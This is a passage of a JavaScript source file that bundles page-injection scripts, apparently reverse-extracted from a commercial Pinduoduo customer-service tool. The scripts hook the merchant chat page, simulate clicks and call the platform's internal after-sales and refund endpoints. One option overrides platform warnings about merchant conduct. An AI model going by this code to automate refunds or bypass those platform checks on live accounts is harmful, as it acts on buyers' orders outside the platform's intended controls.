a=item&&Array.isArray(item.messageList)?item.messageList:[],best=null,bestTs=-1;for(var i=0;i<a.length;i++){var m=a[i]||{};if(!buyer(m,uid))continue;var ts=Number(m.ts||m.create_time||0);if(!best||ts>=bestTs){best=m;bestTs=ts;}}var last=item&&item.lastMessage||{};if(best)return best;if(buyer(last,uid))return last;return null;}q.next=function(){var r=orig();if(!r||!r.rows)return r;var a=list(),f=load(),rows=r.rows;for(var i=0;i<rows.length;i++){var row=rows[i],item=a[row.sourceIndex];if(!item)continue;var m=latest(item,row.uid),id=mid(m);if(!id)continue;row.msgId=id;row.key=row.uid+'::'+id;row.filtered=f.has(row.key);if(m){row.lastText=T(m.content);row.lastRole=T(m.from&&m.from.role);}}var pick=null;for(var j=0;j<rows.length;j++){if(!rows[j].filtered){pick=rows[j];break;}}return {ok:!!pick,reason:pick?'found':(rows.length?'all_filtered':'no_waiting'),index:pick?pick.sourceIndex:-1,count:rows.length,currentUid:r.currentUid,row:pick,rows:rows};};})()
    },
    function () {
      // pdd/107-window..js (origin: 107-window..js, 486 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 107-window..js (486 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__excludeService)return;q.__excludeService=true;var orig=q.next.bind(q);q.next=function(){var r=orig(),rows=(r.rows||[]).filter(function(x){return Number(x.chatTypeId)!==9;}),row=null;for(var i=0;i<rows.length;i++){if(!rows[i].filtered){row=rows[i];break;}}return {ok:!!row,reason:row?'found':(rows.length?'all_filtered':'no_waiting'),index:row?row.sourceIndex:-1,count:rows.length,currentUid:r.currentUid,row:row,rows:rows};};})()
    },
    function () {
      // pdd/109-window..js (origin: 109-window..js, 2308 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 109-window..js (2308 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__noAllTabFallbackPatch)return;q.__noAllTabFallbackPatch=true;function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function state(){try{var e=document.querySelector('#app'),r=e&&e.__vue__,s=r&&r.$store;return s&&s.state||{};}catch(err){return {};}}function nameOf(uid){var a=Array.isArray(state().chatList)?state().chatList:[];for(var i=0;i<a.length;i++){var u=a[i]&&a[i].userInfo||{};if(T(u.uid)===T(uid))return N(u.nickname||u.nick_name||u.nickName||u.name);}return '';}function rowUid(e){try{var ns=[e].concat(Array.prototype.slice.call(e.querySelectorAll('[data-random],[data-uid],[data-user-id]')));for(var i=0;i<ns.length;i++){var v=T(ns[i].getAttribute&&ns[i].getAttribute('data-random')||ns[i].getAttribute&&ns[i].getAttribute('data-uid')||ns[i].getAttribute&&ns[i].getAttribute('data-user-id'));if(!v)continue;if(v.indexOf('-')>=0)v=v.split('-')[0];if(v)return v;}}catch(err){}return '';}function fire(e,type,down){var r=e.getBoundingClientRect(),o={bubbles:true,cancelable:true,composed:true,view:window,button:0,buttons:down?1:0,clientX:r.left+Math.min(30,r.width/2),clientY:r.top+Math.min(16,r.height/2),detail:type==='click'?1:0},ev;if(type.indexOf('pointer')===0&&typeof PointerEvent==='function'){o.pointerId=1;o.pointerType='mouse';o.isPrimary=true;ev=new PointerEvent(type,o);}else{ev=new MouseEvent(type,o);}e.dispatchEvent(ev);}function click(e){try{e.scrollIntoView({block:'center'});}catch(x){}['pointerdown','mousedown','pointerup','mouseup','click'].forEach(function(t){fire(e,t,t==='pointerdown'||t==='mousedown');});}q.switchChat=function(uid,chatTypeId){uid=T(uid);var name=nameOf(uid),rows=Array.prototype.slice.call(document.querySelectorAll('div.chat-item-box.transition'));if(uid){for(var i=0;i<rows.length;i++){if(rowUid(rows[i])===uid){click(rows[i]);return {ok:true,uid:uid,chatTypeId:Number(chatTypeId)||1,method:'dom_uid'};}}}if(name){for(var j=0;j<rows.length;j++){var text=N(rows[j].innerText||rows[j].textContent||'');if(text.indexOf(name)>=0){click(rows[j]);return {ok:true,uid:uid,chatTypeId:Number(chatTypeId)||1,method:'dom_name'};}}}return {ok:false,uid:uid,chatTypeId:Number(chatTypeId)||1,method:'dom_not_found',reason:'dom_row_not_visible'};};})()
    },
    function () {
      // pdd/110-window..js (origin: 110-window..js, 520 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 110-window..js (520 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__finalExcludeServicePatch)return;q.__finalExcludeServicePatch=true;var orig=q.next.bind(q);q.next=function(){var r=orig(),rows=(r&&r.rows||[]).filter(function(x){return Number(x.chatTypeId)!==9;});var row=null;for(var i=0;i<rows.length;i++){if(!rows[i].filtered){row=rows[i];break;}}return {ok:!!row,reason:row?'found':(rows.length?'all_filtered':'no_waiting'),index:row?row.sourceIndex:-1,count:rows.length,currentUid:r&&r.currentUid||'',row:row,rows:rows};};})()
    },
    function () {
      // pdd/111-window..js (origin: 111-window..js, 1715 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 111-window..js (1715 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__keepTabDomClickPatch)return;q.__keepTabDomClickPatch=true;function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function state(){try{var e=document.querySelector('#app'),r=e&&e.__vue__,s=r&&r.$store;return s&&s.state||{};}catch(err){return {};}}function nameOf(uid){var a=Array.isArray(state().chatList)?state().chatList:[];for(var i=0;i<a.length;i++){var u=a[i]&&a[i].userInfo||{};if(T(u.uid)===T(uid))return N(u.nickname||u.nick_name||u.nickName||u.name);}return '';}function fire(e,type,down){var r=e.getBoundingClientRect(),o={bubbles:true,cancelable:true,composed:true,view:window,button:0,buttons:down?1:0,clientX:r.left+Math.min(30,r.width/2),clientY:r.top+Math.min(16,r.height/2),detail:type==='click'?1:0},ev;if(type.indexOf('pointer')===0&&typeof PointerEvent==='function'){o.pointerId=1;o.pointerType='mouse';o.isPrimary=true;ev=new PointerEvent(type,o);}else{ev=new MouseEvent(type,o);}e.dispatchEvent(ev);}function clickDom(uid){var name=nameOf(uid);if(!name)return false;var rows=Array.prototype.slice.call(document.querySelectorAll('div.chat-item-box.transition'));for(var i=0;i<rows.length;i++){var e=rows[i],text=N(e.innerText||e.textContent||'');if(text.indexOf(name)<0)continue;try{e.scrollIntoView({block:'center'});}catch(x){}['pointerdown','mousedown','pointerup','mouseup','click'].forEach(function(t){fire(e,t,t==='pointerdown'||t==='mousedown');});return true;}return false;}var orig=q.switchChat.bind(q);q.switchChat=function(uid,chatTypeId){if(clickDom(uid))return {ok:true,uid:T(uid),chatTypeId:Number(chatTypeId)||1,method:'dom_click'};return orig(uid,chatTypeId);};})()
    },
    function () {
      // pdd/112-window..js (origin: 112-window..js, 5473 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 112-window..js (5473 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function(){var q=window.__zkPddPositionQueue;if(!q||q.__exactReviewQueuePatch)return;q.__exactReviewQueuePatch=true;function T(v){return v===undefined||v===null?'':String(v);}function N(v){return T(v).replace(/\s+/g,' ').trim();}function load(){try{var a=JSON.parse(sessionStorage.getItem('zk_pdd_filtered_msg_ids')||'[]');return new Set(Array.isArray(a)?a:[]);}catch(e){return new Set();}}function getState(){try{var e=document.querySelector('#app'),r=e&&e.__vue__,s=r&&r.$store;return s&&s.state||{};}catch(err){return {};}}function list(){var s=getState();return Array.isArray(s.chatList)?s.chatList:[];}function bucket(){return Math.floor(Date.now()/600000);}function rowUid(e){try{var ns=[e].concat(Array.prototype.slice.call(e.querySelectorAll('[data-random],[data-uid],[data-user-id]')));for(var i=0;i<ns.length;i++){var v=T(ns[i].getAttribute&&ns[i].getAttribute('data-random')||ns[i].getAttribute&&ns[i].getAttribute('data-uid')||ns[i].getAttribute&&ns[i].getAttribute('data-user-id'));if(!v)continue;if(v.indexOf('-')>=0)v=v.split('-')[0];if(v)return v;}}catch(err){}return '';}function itemName(item){var u=item&&item.userInfo||{};return N(u.nickname||u.nick_name||u.nickName||u.name);}function reviewTargets(){var heads=Array.prototype.slice.call(document.querySelectorAll('div,span')).filter(function(e){var t=N(e.innerText||e.textContent||'');return t.indexOf('已被自动回复')>=0&&t.indexOf('对话待复核')>=0;});heads.sort(function(a,b){return N(a.innerText||a.textContent||'').length-N(b.innerText||b.textContent||'').length;});if(!heads.length)return [];var head=heads[0],txt=N(head.innerText||head.textContent||''),m=txt.match(/(\d+)\s*个对话待复核/),limit=m?Math.max(1,Number(m[1])):2,hr=head.getBoundingClientRect();var rows=Array.prototype.slice.call(document.querySelectorAll('div.chat-item-box.transition')).filter(function(e){var r=e.getBoundingClientRect();return r.width>0&&r.height>0&&r.top>=hr.bottom-2;}).sort(function(a,b){return a.getBoundingClientRect().top-b.getBoundingClientRect().top;});var out=[],a=list();for(var i=0;i<rows.length&&out.length<limit;i++){var text=N(rows[i].innerText||rows[i].textContent||''),uid=rowUid(rows[i]);if(!uid){var best=null,score=-1;for(var j=0;j<a.length;j++){var nm=itemName(a[j]),last=a[j]&&a[j].lastMessage||{},preview=N(last.content||last.summary||'');if(!nm||text.indexOf(nm)<0)continue;var sc=nm.length+(preview&&text.indexOf(preview.slice(0,6))>=0?100:0);if(sc>score){score=sc;best=a[j];}}uid=T(best&&best.userInfo&&best.userInfo.uid);}if(uid)out.push({uid:uid,text:text});}return out;}function visibleRows(){return Array.prototype.slice.call(document.querySelectorAll('div.chat-item-box.transition')).map(function(e){return {uid:rowUid(e),text:N(e.innerText||e.textContent||'')};}).filter(function(x){return x.text;});}function stale(t){return /昨天|前天|\d{4}\/\d{1,2}\/\d{1,2}|\d{1,2}月\d{1,2}日/.test(t);}function active(t){return /待回复|已等待|已超时|NEW|新消息|预警|纠纷预警|请立即跟进|\d+分\d+秒|\d+分钟|\d+秒|\d+小时/.test(t);}function visible(row,items){var name=T(row&&row.name);for(var i=0;i<items.length;i++){if(T(items[i].uid)===T(row.uid)||(name&&items[i].text.indexOf(name)>=0))return items[i].text;}return '';}function hasBuyer(item,uid){var a=item&&Array.isArray(item.messageList)?item.messageList:[];for(var i=a.length-1;i>=0;i--){var m=a[i]||{},f=m.from||{};if(T(f.role)==='user'||T(f.uid)===uid||Number(m.need_reply)===1)return true;}var last=item&&item.lastMessage||{},lf=last.from||{};return T(lf.role)==='user'||T(lf.uid)===uid||Number(last.need_reply)===1;}function argue(item,last,vt){var u=item&&item.userInfo||{},text=N([item&&item.argueText,item&&item.argueInfo,item&&item.remindText,item&&item.tagText,item&&item.flagText,u&&u.argueText,last&&last.content,last&&last.summary,vt].join(' '));return !!(item&&(item.isArgue||item.is_argue||item.argue||item.dispute||Number(item.argueStatus)>0))||!!(last&&(last.isArgue||last.is_argue||last.argue||last.dispute))||text.indexOf('纠纷预警')>=0||text.indexOf('请立即跟进')>=0;}function next(){var d=q.dump();if(!d||!d.ok)return d;var a=list(),vis=visibleRows(),targets=reviewTargets(),reviewRows=[],reviewUids={},stamp=bucket();for(var i=0;i<targets.length;i++){var uid=T(targets[i].uid),item=null;for(var j=0;j<a.length;j++){if(T(a[j]&&a[j].userInfo&&a[j].userInfo.uid)===uid){item=a[j];break;}}reviewUids[uid]=1;reviewRows.push({uid:uid,name:itemName(item),msgId:'review@'+stamp,unReplyTs:0,scoreTs:Date.now(),waitSeconds:0,key:uid+'::review@'+stamp,filtered:load().has(uid+'::review@'+stamp),isCurrent:uid===T(d.currentUid),clickOnly:true,review:true,argue:false,offline:false,chatTypeId:Number(item&&item.chat_type_id||1),sourceIndex:item?Number(a.indexOf(item)):-1,lastText:T(item&&item.lastMessage&&item.lastMessage.content),lastRole:T(item&&item.lastMessage&&item.lastMessage.from&&item.lastMessage.from.role)});}var normal=[];for(var k=0;k<(d.rows||[]).length;k++){var row=d.rows[k],idx=Number(row.sourceIndex),item=a[idx]||{},last=item.lastMessage||{},vt=visible(row,vis);if(reviewUids[T(row.uid)]||!vt||(stale(vt)&&!active(vt)))continue;row.argue=argue(item,last,vt);row.clickOnly=row.argue&&!hasBuyer(item,row.uid);normal.push(row);}var rows=reviewRows.concat(normal),pick=null;for(var x=0;x<rows.length;x++){if(!rows[x].filtered){pick=rows[x];break;}}return {ok:!!pick,reason:pick?'found':(rows.length?'all_filtered':'no_visible_pending'),index:pick?pick.sourceIndex:-1,count:rows.length,currentUid:d.currentUid,row:pick,rows:rows};}q.next=next;q.reviewTargets=reviewTargets;})()
    },
    function () {
      // pdd/117-window..js (origin: 117-window..js, 26655 chars)
      /*
 * vendor: 来自智客AI v3.0.75 的注入脚本（逆向提取，仅内部研究用）
 * 原始片段: 117-window..js (26655 字符)
 * 分组: pdd
 * 由 scripts/vendorize.js 自动导入，请勿手工修改。
 */
(function () {
  "use strict";

  var API = {
    recentOrders: "/latitude/order/recentGrouped",
    allOrders: "/latitude/order/userAllOrder",
    existingAfterSales: "/mercury/chat/afterSales/queryList",
    refundInfo: "/plateau/message/ask_refund_apply/infoV2",
    submitRefund: "/plateau/message/ask_refund_apply/send",
    replenishReasons: "/latitude/afterSales/replenishment/getApplicationReason",
    replenishDetail: "/latitude/afterSales/replenishment/getDetail",
    submitReplenish: "/latitude/afterSales/replenishment/sendReplenishmentCard",
    exchangeDetail: "/longtitude/afterSales/merchantForExchange/getDetail",
    submitExchange: "/longtitude/afterSales/merchantForExchange/sendExchangeCard",
    repairDetail: "/longtitude/applyAfsForCustomers/getDetail",
    submitRepair: "/longtitude/applyAfsForCustomers/sendRepairCard"
  };

  var TYPE = {
    refund: 1,
    returnRefund: 2,
    replenishment: 3,
    exchange: 4,
    repair: 5
  };

  var DEFAULT_REASON_LABEL = "其他";

  var REFUND_REASONS = [
    { value: 103, label: "不喜欢、效果不好" },
    { value: 104, label: "不想要了" },
    { value: 275, label: "缺货" },
    { value: 4000, label: "发货慢" },
    { value: 97, label: "质量问题" },
    { value: 99, label: "卖家发错货" },
    { value: 262, label: "空包裹" },
    { value: 111, label: "其他原因" },
    { value: 90, label: "收到商品少件（含少配件）" },
    { value: 91, label: "商品破损或污渍" }
  ];

  var RETURN_REFUND_REASONS = [
    { value: 87, label: "不喜欢、效果不好" },
    { value: 88, label: "不想要了" },
    { value: 81, label: "质量问题" },
    { value: 83, label: "卖家发错货" },
    { value: 195, label: "空包裹" },
    { value: 95, label: "其他原因" },
    { value: 90, label: "收到商品少件（含少配件）" },
    { value: 91, label: "商品破损或污渍" }
  ];

  function sleep(ms) {
    return new Promise(function (resolve) {
      setTimeout(resolve, Math.max(0, ms));
    });
  }

  function text(value) {
    return value == null ? "" : String(value).trim();
  }

  function clone(value) {
    return JSON.parse(JSON.stringify(value));
  }

  function getCurrentUid() {
    var direct = [
      window.customeruid,
      window.customerUid,
      window.currentCustomerUid
    ];
    for (var i = 0; i < direct.length; i++) {
      if (text(direct[i])) return text(direct[i]);
    }

    var active = document.querySelector(
      ".chat-item.active[data-uid]," +
      ".chat-item.active[data-user-id]," +
      "[data-active='true'][data-uid]"
    );
    if (active) {
      return text(
        active.getAttribute("data-uid") ||
        active.getAttribute("data-user-id")
      );
    }

    try {
      var app = document.querySelector("#app");
      var root = app && app.__vue__;
      var state = root && root.$store && root.$store.state;
      var paths = [
        ["currentChat", "userInfo", "uid"],
        ["activeChat", "userInfo", "uid"],
        ["chat", "currentChat", "userInfo", "uid"],
        ["chatInfo", "uid"]
      ];
      for (var p = 0; p < paths.length; p++) {
        var current = state;
        for (var j = 0; j < paths[p].length && current; j++) {
          current = current[paths[p][j]];
        }
        if (text(current)) return text(current);
      }
    } catch (error) {}

    return "";
  }

  function findVmWithAxios(vm, seen) {
    if (!vm || seen.has(vm)) return null;
    seen.add(vm);
    if (vm.$axios && typeof vm.$axios.post === "function") return vm;

    var children = vm.$children || [];
    for (var i = 0; i < children.length; i++) {
      var found = findVmWithAxios(children[i], seen);
      if (found) return found;
    }
    return null;
  }

  function getPageAxios() {
    var app = document.querySelector("#app");
    var root = app && app.__vue__;
    var vm = findVmWithAxios(root, new Set());
    return vm && vm.$axios;
  }

  function normalizeAxiosResult(value) {
    // 页面的 this.$axios 会把接口 result 自动解包。
    // 同时兼容原生 AxiosResponse 和未解包的完整接口响应。
    if (
      value &&
      typeof value === "object" &&
      value.data != null &&
      (
        value.config ||
        value.headers ||
        value.status ||
        value.statusText
      )
    ) {
      value = value.data;
    }
    if (
      value &&
      typeof value === "object" &&
      Object.prototype.hasOwnProperty.call(value, "success")
    ) {
      return value;
    }
    return {
      success: true,
      errorCode: 1000000,
      result: value
    };
  }

  async function directRequest(method, path, body) {
    var options = {
      method: method,
      credentials: "include",
      headers: {
        "Accept": "application/json, text/plain, */*",
        "X-Requested-With": "XMLHttpRequest"
      }
    };
    if (body != null) {
      options.headers["Content-Type"] = "application/json;charset=UTF-8";
      options.body = JSON.stringify(body);
    }

    var response = await fetch(path, options);
    var raw = await response.text();
    var data;
    try {
      data = JSON.parse(raw || "{}");
    } catch (error) {
      data = { raw: raw };
    }
    if (!response.ok) {
      throw new Error("HTTP " + response.status + ": " + raw.slice(0, 500));
    }
    return data;
  }

  async function api(method, path, body) {
    var axios = getPageAxios();
    if (axios) {
      if (method === "GET") {
        return normalizeAxiosResult(await axios.get(path));
      }
      return normalizeAxiosResult(await axios.post(path, body || {}));
    }
    return directRequest(method, path, body);
  }

  function apiSuccess(data) {
    if (data === true) return true;
    if (!data || data.success !== true) return false;
    return (
      data.errorCode == null ||
      Number(data.errorCode) === 1000000 ||
      Number(data.error_code) === 1000000
    );
  }

  function apiError(data) {
    if (!data) return "接口返回空";
    return (
      text(data.message) ||
      text(data.errorMsg) ||
      text(data.error_msg) ||
      JSON.stringify(data).slice(0, 500)
    );
  }

  function actionError(data, label) {
    var source = data && data.response && data.response.data
      ? data.response.data
      : data;
    var code = Number(
      source && (source.errorCode || source.error_code)
    );
    if (code === 43002) {
      return new Error(
        label + "：平台提示商家沟通态度问题，前端可设置 insistSubmit:true 再提交"
      );
    }
    if (code === 43005) {
      return new Error(
        label + "：平台提示严重沟通态度问题，前端可设置 insistSubmit:true 再提交"
      );
    }
    if (code === 43001) {
      return new Error(label + "：拼多多登录会话已过期");
    }
    return new Error(label + "：" + apiError(source));
  }

  function resolveReason(input, options, label) {
    var value = input;
    if (
      typeof value === "object" &&
      value !== null &&
      Object.prototype.hasOwnProperty.call(value, "value")
    ) {
      value = value.value;
    }
    if (typeof value === "number" || /^\d+$/.test(text(value))) {
      return Number(value);
    }

    var keyword = text(value);
    if (!keyword) {
      throw new Error("缺少" + label + "；请传原因 value 或 label");
    }
    var matches = options.filter(function (item) {
      return text(item.label) === keyword || text(item.label).indexOf(keyword) >= 0;
    });
    if (!matches.length) {
      throw new Error(
        "没有找到" + label + "：" + keyword + "。可选：" +
        options.map(function (item) {
          return item.value + "=" + item.label;
        }).join("，")
      );
    }
    if (matches.length > 1) {
      throw new Error(
        "原因匹配到多个，请改传 value：" +
        matches.map(function (item) {
          return item.value + "=" + item.label;
        }).join("，")
      );
    }
    return Number(matches[0].value);
  }

  function toCents(input) {
    var yuan = input.Amount;
    if (yuan == null || yuan === "") {
      throw new Error("缺少 Amount（单位：元）");
    }
    return Math.round(Number(yuan) * 100);
  }

  async function listRecentOrders(uid) {
    var result = await api("POST", API.recentOrders, {
      uid: Number(uid),
      pageNo: 1,
      pageSize: 20,
      version: 2
    });
    return result && result.result && Array.isArray(result.result.resultList)
      ? result.result.resultList
      : [];
  }

  async function listAllOrders(uid) {
    var result = await api("POST", API.allOrders, {
      pageNo: 1,
      pageSize: 20,
      showHistory: true,
      uid: String(uid)
    });
    return result && result.result && Array.isArray(result.result.orders)
      ? result.result.orders
      : [];
  }

  async function findOrder(orderSn, uid) {
    var recent = await listRecentOrders(uid);
    var order = recent.find(function (item) {
      return text(item.orderSn) === orderSn;
    });
    if (order) return order;

    var all = await listAllOrders(uid);
    return all.find(function (item) {
      return text(item.orderSn) === orderSn;
    }) || null;
  }

  async function checkExistingAfterSales(orderSn) {
    var data = await api("POST", API.existingAfterSales, {
      orderSns: [orderSn]
    });
    if (!apiSuccess(data)) {
      throw new Error("查询已有售后失败：" + apiError(data));
    }
    var map = data.result && data.result.orderSn2AfterSalesListMap || {};
    var value = map[orderSn];
    if (Array.isArray(value)) return value;
    if (value && typeof value === "object") return [value];
    return [];
  }

  function triggerSupports(trigger, bitFromRight) {
    var value = Number(trigger);
    if (!Number.isFinite(value) || value < 0) return false;
    return Math.floor(value / Math.pow(2, bitFromRight)) % 2 === 1;
  }

  async function loadTypeData(orderSn) {
    function optional(promise) {
      return promise.catch(function (error) {
        return {
          success: false,
          errorMsg: text(error && error.message) || String(error)
        };
      });
    }
    var results = await Promise.all([
      api("POST", API.refundInfo, { order_sn: orderSn }),
      optional(api("GET", API.replenishReasons, null)),
      optional(api("POST", API.replenishDetail, { orderSn: orderSn })),
      optional(api("POST", API.exchangeDetail, { orderSn: orderSn })),
      optional(api("POST", API.repairDetail, { orderSn: orderSn }))
    ]);
    return {
      refundInfo: results[0],
      replenishReasons: results[1],
      replenishDetail: results[2],
      exchangeDetail: results[3],
      repairDetail: results[4]
    };
  }

  async function inspect(orderSn, options) {
    var opts = options || {};
    orderSn = text(orderSn);
    if (!orderSn) throw new Error("缺少 orderSn");

    var uid = text(opts.uid) || getCurrentUid();
    if (!uid) throw new Error("没有读取到买家 UID，请显式传 uid");

    var existing = await checkExistingAfterSales(orderSn);
    var typeData = await loadTypeData(orderSn);
    var order = await findOrder(orderSn, uid);

    var infoData = typeData.refundInfo;
    if (!apiSuccess(infoData) || !infoData.result) {
      throw new Error("读取售后能力失败：" + apiError(infoData));
    }
    var info = infoData.result;

    var replenish = typeData.replenishDetail;
    var exchange = typeData.exchangeDetail;
    var repair = typeData.repairDetail;
    var replenishResult = replenish && replenish.result || {};
    var exchangeResult = exchange && exchange.result || {};
    var repairResult = repair && repair.result || {};
    var replenishReasons = Array.isArray(typeData.replenishReasons && typeData.replenishReasons.result)
      ? typeData.replenishReasons.result
      : [];
    var repairReasons = Array.isArray(repairResult.showReasonForRepair)
      ? repairResult.showReasonForRepair
      : [];

    var available = [];
    if (triggerSupports(info.trigger, 0)) {
      available.push({
        type: TYPE.refund,
        name: "refund",
        label: info.is_only_refund_gray ? "退款" : "仅退款"
      });
    }
    if (triggerSupports(info.trigger, 1)) {
      available.push({ type: TYPE.returnRefund, name: "returnRefund", label: "退货退款" });
    }
    if (replenishResult.inGray && replenishResult.isApply) {
      available.push({ type: TYPE.replenishment, name: "replenishment", label: "补寄" });
    }
    if (exchangeResult.inGray && exchangeResult.canShow) {
      available.push({ type: TYPE.exchange, name: "exchange", label: "换货" });
    }
    if (repairResult.canShowRepair) {
      available.push({ type: TYPE.repair, name: "repair", label: "维修" });
    }

    var result = {
      orderSn: orderSn,
      uid: uid,
      order: order,
      notDelivered: Number(info.shipping_status) === 0,
      shippingPolicy: Number(info.shipping_status) === 0
        ? "订单尚未发货，平台仅允许退款，不允许退货退款、换货、维修"
        : "订单已发货，可按平台返回的可选类型继续",
      existingAfterSales: existing,
      hasExistingAfterSales: existing.length > 0,
      info: info,
      available: available,
      reasons: {
        refund: REFUND_REASONS,
        returnRefund: RETURN_REFUND_REASONS,
        replenishment: replenishReasons,
        repair: repairReasons
      },
      detail: {
        replenishment: replenishResult,
        exchange: exchangeResult,
        repair: repairResult
      }
    };

    console.group("[拼多多售后检查] " + orderSn);
    console.log("订单：", order);
    console.log("已有售后：", existing);
    console.log("可选类型：", available);
    console.log("退款信息：", info);
    console.log("补寄原因：", replenishReasons);
    console.log("维修原因：", repairReasons);
    console.log("完整结果：", result);
    console.groupEnd();
    return result;
  }

  function ensureCanSubmit(context, type, options) {
    if (context.hasExistingAfterSales && options.allowExisting !== true) {
      throw new Error(
        "该订单已有售后，默认阻止重复提交：" +
        JSON.stringify(context.existingAfterSales)
      );
    }
    if (Number(context.info.shipping_status) === 0) {
      if (type === TYPE.returnRefund) {
        throw new Error("订单尚未发货，平台不允许申请退货退款，只能申请退款");
      }
      if (type === TYPE.exchange) {
        throw new Error("订单尚未发货，平台不允许申请换货，只能申请退款");
      }
      if (type === TYPE.repair) {
        throw new Error("订单尚未发货，平台不允许申请维修，只能申请退款");
      }
    }
    var supported = context.available.some(function (item) {
      return item.type === type;
    });
    if (!supported) {
      throw new Error(
        "当前订单不支持该售后类型 type=" +
        type +
        "。可用类型：" +
        (context.available.length
          ? context.available.map(function (item) {
              return item.label + "(" + item.type + ")";
            }).join("、")
          : "无") +
        "，trigger=" +
        context.info.trigger
      );
    }
  }

  function buildRefundDefaultMessage(info, afterSalesType) {
    var prefix = info.judge_merchant_res_defect_codes
      ? "亲亲，实在抱歉～"
      : "亲亲，";
    var position = info.send_card_before_message ? "上方" : "下方";
    if (afterSalesType === TYPE.returnRefund) {
      return prefix +
        "这边帮您申请退货退款" +
        (info.can_compensate ? "（享退货包运费）" : "") +
        "，您看可以吗？若同意可以点击" +
        position +
        "卡片按钮哦～";
    }
    return prefix +
      (info.is_only_refund_gray
        ? "这边帮您申请退款，"
        : "这边帮您申请仅退款，") +
      (info.do_received ? "您无需退货，" : "") +
      "您看可以吗？若同意可以点击" +
      position +
      "卡片按钮哦～";
  }

  function buildReposeInfo(detail) {
    var source = detail || {};
    return {
      userName: source.userName == null ? null : source.userName,
      mobile: source.mobile == null ? null : source.mobile,
      provinceId: source.provinceId == null ? null : source.provinceId,
      provinceName: source.provinceName == null ? null : source.provinceName,
      cityId: source.cityId == null ? null : source.cityId,
      cityName: source.cityName == null ? null : source.cityName,
      districtId: source.districtId == null ? null : source.districtId,
      districtName: source.districtName == null ? null : source.districtName,
      address: source.address == null ? null : source.address,
      isApply: source.isApply === true,
      inGray: source.inGray === true,
      orderSn: source.orderSn == null ? null : source.orderSn,
      mallId: source.mallId == null ? null : source.mallId,
      uid: source.uid == null ? null : source.uid
    };
  }

  async function prepareRefund(input, afterSalesType) {
    var opts = input || {};
    var context = opts.context || await inspect(opts.orderSn, opts);
    ensureCanSubmit(context, afterSalesType, opts);

    var reasons = afterSalesType === TYPE.refund
      ? context.reasons.refund
      : context.reasons.returnRefund;
    var reason = resolveReason(
      opts.reason != null
        ? opts.reason
        : (opts.questionType != null ? opts.questionType : DEFAULT_REASON_LABEL),
      reasons,
      afterSalesType === TYPE.refund ? "退款原因" : "退货退款原因"
    );
    var notDelivered = Number(context.info.shipping_status) === 0;
    var userShipStatus = Number(opts.userShipStatus);
    if (opts.received === true) userShipStatus = 2;
    if (opts.received === false) userShipStatus = 1;
    if (notDelivered) userShipStatus = 1;
    if (
      userShipStatus !== 1 &&
      userShipStatus !== 2 &&
      context.info.do_received === true
    ) {
      userShipStatus = 2;
    }
    if (
      userShipStatus !== 1 &&
      userShipStatus !== 2 &&
      context.info.do_received === false
    ) {
      userShipStatus = 1;
    }
    if (
      userShipStatus !== 1 &&
      userShipStatus !== 2 &&
      context.order &&
      Number(context.order.shippingStatus) === 0
    ) {
      userShipStatus = 1;
    }
    if (userShipStatus !== 1 && userShipStatus !== 2) {
      throw new Error("请传 userShipStatus 或 received：1=未收到货，2=已收到货");
    }

    var amount;
    var forceFullAmount =
      notDelivered ||
      context.info.cash_amount_lock === true ||
      afterSalesType === TYPE.returnRefund;
    if (afterSalesType === TYPE.returnRefund) {
      amount = Number(context.info.total_amount || 0);
      if (amount <= 0) {
        throw new Error("退货退款订单全额为空，无法提交");
      }
    } else if (forceFullAmount) {
      amount = Number(context.info.total_amount || 0);
    } else {
      if (
        opts.Amount == null ||
        opts.Amount === ""
      ) {
        throw new Error(
          "订单已发货，申请仅退款必须填写 Amount（单位：元）"
        );
      }
      amount = toCents(opts);
    }
    if (amount <= 0) throw new Error("退款金额必须大于0");
    var totalAmount = Number(context.info.total_amount || 0);
    if (totalAmount > 0 && amount > totalAmount) {
      throw new Error("退款金额不能超过 " + (totalAmount / 100).toFixed(2) + " 元");
    }

    var defaultMessage = buildRefundDefaultMessage(
      context.info,
      afterSalesType
    );
    var message = text(opts.message) || defaultMessage;
    var body = {
      order_sn: context.orderSn,
      after_sales_type: afterSalesType,
      user_ship_status: userShipStatus,
      question_type: reason,
      refund_amount: amount,
      reposeInfo: buildReposeInfo(context.detail.replenishment),
      message: message,
      manualEditedNote: opts.manualEditedNote == null
        ? message !== defaultMessage
        : opts.manualEditedNote === true,
      send_card_before_message: context.info.send_card_before_message === true
    };

    if (context.info.need_mobile === true && text(opts.mobile)) {
      body.mobile = text(opts.mobile);
    }
    if (opts.deliverGoodsType != null) {
      body.deliver_goods_type = Number(opts.deliverGoodsType);
    }
    if (Array.isArray(opts.shipmentBatchListToCancel)) {
      body.shipment_batch_list_to_cancel = opts.shipmentBatchListToCancel;
    }
    if (opts.insistSubmit === true) body.insist_submit = true;

    return { context: context, body: body };
  }

  async function submitPrepared(prepared, options) {
    var opts = options || {};
    if (opts.submit !== true) {
      console.group("[拼多多售后预览]");
      console.log("只预览，不会提交。确认后加 submit:true");
      console.log(prepared.body);
      console.groupEnd();
      return { submitted: false, body: prepared.body };
    }
    return { submitted: true, body: prepared.body };
  }

  async function submitAction(path, body, label) {
    var result;
    try {
